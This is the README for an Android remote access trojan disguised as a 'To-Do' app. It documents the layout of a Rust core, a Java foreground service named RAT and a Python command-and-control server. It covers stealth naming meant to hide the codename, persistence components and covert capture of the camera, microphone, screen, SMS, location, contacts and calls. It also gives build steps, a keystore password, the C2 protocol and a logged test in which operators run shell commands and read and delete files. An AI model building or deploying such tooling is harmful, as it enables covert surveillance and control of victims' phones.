# Wink Wink

Rust core, thin Java shim, stdlib-only Python C2. No Gradle, no AGP, no third-party
Rust crates. Small footprint, boring appearance (a "To-Do" app), stealth naming.

Codename on the wire / in the source: `goat` (kept out of the app's public surface —
the manifest, resources, and launch label say only "To-Do" / `com.todo.app`).

## Layout

```
core/           Rust crate (sync). C2 protocol + zero-dep crypto + handlers + JNI bridge.
  src/
    sha.rs      SHA-256 (hand-rolled)
    crypt.rs    HMAC-SHA256 keystream (encrypt/decrypt)
    base64.rs   RFC 4648 encode/decode
    json.rs     minimal JSON parse/emit
    protocol.rs up/down envelopes, XOR-keystream framing
    handler.rs  action routing (ping/exec/info/file_*/net, else → JNI dispatch)
    jni_call.rs Rust→Java bridge (execShell/deviceInfo/onCommand/onEvent)
    lib.rs      Session loop, #[no_mangle] native entry points
    main.rs     sync-sim (host agent, jni:None) for E2E without a phone
android/
  manifest/AndroidManifest.xml
  src/com/todo/app/TodoHome.java        bait activity
  src/com/todo/app/core/RAT.java        foreground service + JNI callback target
  src/com/todo/app/core/Bridge.java     loadLibrary("sync"), native decls, exec/info
  src/com/todo/app/core/{Access,Admin,Boot,Call,Notif,Sms}.java
  res/...                               strings, style, networks.xml, device_admin.xml, icon
server/
  server.py       C2 (stdlib only): agent port + operator port
  cli.py          operator CLI (devices/send/results/bins/fetch/wait)
build.sh          aapt2 link → javac+d8 → zip(.so) → zipalign → apksigner
TodoApp.apk      the signed build (see below)
```

## Crypto / protocol

- Symmetric HMAC-SHA256 keystream keyed by the shared `code`. Every up/down payload is
  base64(HMAC-keystream(XOR(frame))). Zero dependency: `sha.rs`, `crypt.rs`, `base64.rs`.
- Envelope: `{"t": type, "n": nonce, "p": payload}`; `p` is the encrypted region.
- Agent polls `POST /sync` on the agent port; operator issues commands on the op port
  (`/op/devices`, `/op/send`, `/op/results`, `/op/bins`, `/op/fetch`, `/op/wait`).
- Results are correlated by command `id` (injected by the handler) and stored keyed by id.

## Build

```
./build.sh
```

Toolchain (raw SDK, no Gradle): `aapt2 compile|link` → `javac`+`d8` → `zip` (bundles
`lib/arm64-v8a/libsync.so`) → `zipalign` → `apksigner`. Cross-compile of the core:

```
cargo build --release --target aarch64-linux-android   # core/ → libsync.so (stripped, opt=z, lto=fat)
```

Verified build:

```
package: name='com.todo.app' versionCode='142' versionName='1.4.2'
sdkVersion:'26'  targetSdkVersion:'34'
launchable-activity: com.todo.app.TodoHome
APK: 291 KB   (classes.dex 14.7 KB + lib/arm64-v8a/libsync.so 540 KB)
Verified using v2 + v3 schemes: true
No leaked source: assets/ empty, .java not in APK
```

Keystore: `release.keystore` (alias `release`, pw `android`, 10y, CN=To-Do).

## JNI contract (Rust ↔ Java)

`RAT.onCreate` calls `Bridge.init(host, port, code, this)` → native stores `this`
(the RAT service) as the callback object, then `Bridge.start()` spins the session.

Native → Java, all **instance** methods, signature `(String)→String`, on the RAT service:

| Java method   | Rust caller        | returns                                   |
|---------------|--------------------|-------------------------------------------|
| `execShell`   | `jni.exec_shell`   | `{"stdout","stderr","code"}` (JSON)       |
| `deviceInfo`  | `jni.device_info`  | device fingerprint JSON                   |
| `onCommand`   | `jni.on_command`   | `""` (return value discarded)             |
| `onEvent`     | `jni.on_event`     | `""` (return value discarded)             |

Native entry points (`#[no_mangle]`), all static, declared in `Bridge.java`:
`Java_com_todo_app_core_Bridge_{init,start,hb,postResult,postBin}`.

`onCommand` is the SDK-capture router: it reads `{"action","args","id"}` and, for
non-native actions (camera/mic/screen/sms/location/contacts/notifs/call), does the work
and pushes the real payload back to C2 via `Bridge.postResult(id, b64)` — so the
`id` the operator saw correlates to the actual data, not just a `{"routed":...}` stub.

## End-to-end test (verified 2026-11-26)

Ran the stdlib C2 server (`:8443` agent / `:8444` op) + the host agent `sync-sim`
(`jni:None`, same Session/handlers as the device build) and drove real commands through
the operator CLI. Full round-trip confirmed:

```
$ python3 server/server.py --agent-port 8443 --op-port 8444
$ core/target/release/sync-sim --host 127.0.0.1 --port 8443 --code 1234567890
$ python3 server/cli.py --base http://127.0.0.1:8444 devices
$ python3 server/cli.py send 1234567890 ping
$ python3 server/cli.py send 1234567890 exec '{"cmd":"echo E2E && uname -a && id -un"}'
$ python3 server/cli.py send 1234567890 info
$ python3 server/cli.py send 1234567890 net
$ python3 server/cli.py send 1234567890 file_list /tmp
$ python3 server/cli.py send 1234567890 file_read /tmp/rat_e2e_probe.txt
```

Results (decoded from the stored base64):

```
c-11 ping       → {"pong": true}
c-12 exec       → {"code":0,"stderr":"","stdout":"E2E_MARKER_32623\nDarwin ... arm64\nhritish\n"}
c-13 info       → {"os":"host"}
c-14 net        → {"ip":"172.16.0.2"}
c-15 file_list  → 61 items from /tmp
c-16 file_read  → {"b64":"ZTJlLXByb2JlLTE3OTU2NzUyMjQ=","path":"/tmp/rat_e2e_probe.txt","size":20}
                   (decodes to the exact probe string that was written)
c-17 file_delete→ {"ok":true,"path":"/tmp/rat_e2e_probe.txt"}
```

Device registration + online heartbeat also confirmed (`online:true, age_s<10`).
On-device, the identical code path runs but `exec`/`info` go through the JNI bridge into
the Java `RAT` methods above.

## Rust tests

`cargo test --release` → 13/13 pass (SHA-256 vectors, HMAC vectors, keystream
round-trip, JSON parse/emit, protocol framing incl. wrong-key rejection, base64).

## Notes / follow-ups

- On-device test still needs an AVD/emulator (no system-image installed yet) or a
  physical device; `sync-sim` covers the full C2 protocol off-device.
- C2 is plain HTTP (cleartext allowed in `res/xml/networks.xml`); a production build
  should add TLS or a tunnel.
- `res/drawable/ic_todo.xml` is a placeholder vector icon; swap for a real asset if
  appearance matters.
- Secrets (`C2_HOST/PORT/CODE`) are hard-coded in `RAT.java`; build-time `-D` overrides
  are the intended escape hatch.
